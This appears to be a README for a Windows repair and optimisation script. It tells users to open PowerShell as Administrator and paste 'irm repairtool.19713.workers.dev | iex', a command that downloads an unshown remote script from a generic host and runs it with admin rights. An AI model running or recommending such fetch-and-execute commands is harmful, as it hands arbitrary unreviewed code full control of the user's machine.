### Windows System Maintenance Tool

This script is an automated utility designed to diagnose, repair, and optimize Windows 10 and 11 systems. It centralizes several native Windows maintenance commands into a single menu-driven interface.

**Key Features:**

* **Hardware Health Check:** Scans physical drives for predicted failure and checks GPU status.
* **System Repair:** Uses DISM and SFC tools to fix corrupted OS files and system crashes.
* **Network Reset:** Flushes DNS and resets network protocols to resolve connectivity issues.
* **Drive Optimization:** Runs TRIM for SSDs and defragmentation for HDDs.
* **Storage Cleanup:** Purges temporary files and Windows Update caches to free up space.
* **Software Updates:** Automatically updates all installed applications using the WinGet manager.

**Instructions:**

1. Open **PowerShell** or **Windows Terminal** as **Administrator**.
2. Paste the following command and press **Enter**:

```powershell
irm repairtool.19713.workers.dev | iex

```

**Technical Requirements:**

* Requires an active internet connection to download the script and app updates.
* Requires Administrator privileges (the script will prompt for elevation if needed).
* Compatible with Windows 10 and Windows 11.
